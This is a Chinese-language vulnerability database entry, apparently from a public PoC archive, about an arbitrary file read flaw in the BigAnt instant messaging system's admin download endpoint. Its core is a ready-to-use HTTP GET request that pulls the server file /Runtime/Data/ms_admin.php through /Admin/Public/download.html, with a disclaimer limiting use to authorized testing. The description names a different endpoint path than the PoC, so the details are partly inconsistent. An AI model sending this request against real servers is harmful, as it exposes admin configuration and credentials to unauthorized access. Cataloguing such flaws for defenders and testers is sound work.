---
title: 大蚂蚁即时通信系统 /Admin/Public/download.html 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 大蚂蚁即时通信系统
published: '2026-03-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/8bRUiIWHM4SEJmWprW0QK5Hd5leXkYp-inBjFTwDt8E0pPomyfW07hgWBkIiwVKgzBUL8XZvgSjGRlK0V_U29miuVssacovBXv_DrqbaOaGcllCvyvoftAqUcPysWHSugWwtc44
references:
- https://mrxn.net/jswz/bigant-Public-download.html
- https://security.zone.ci/secarticles/wx/502691.html
- https://www.gm7.org/archives/45233
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
---

# 大蚂蚁即时通信系统 /Admin/Public/download.html 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8bRUiIWHM4SEJmWprW0QK5Hd5leXkYp-inBjFTwDt8E0pPomyfW07hgWBkIiwVKgzBUL8XZvgSjGRlK0V_U29miuVssacovBXv_DrqbaOaGcllCvyvoftAqUcPysWHSugWwtc44) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：大蚂蚁即时通信系统
- **收录日期**：2026-03-09
- **PoC 状态**：Public

## 描述

杭州九麒科技 BigAnt-Admin /Api/Update/down.html 接口存在文件读取漏洞，未经身份攻击者可通过该漏洞在服务器端任意文件读取。攻击者可以利用该漏洞读取设备上的任意文件内容，导致敏感信息泄露。

## PoC

```http
GET /Admin/Public/download.html?a=download&file=/Runtime/Data/ms_admin.php&name=README.txt HTTP/1.1
```

独立文件：[`pocs/2026/2026_大蚂蚁即时通信系统-admin-public-download-html-文件读取漏洞.http`](../../pocs/2026/2026_大蚂蚁即时通信系统-admin-public-download-html-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/bigant-Public-download.html
- https://security.zone.ci/secarticles/wx/502691.html
- https://www.gm7.org/archives/45233
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
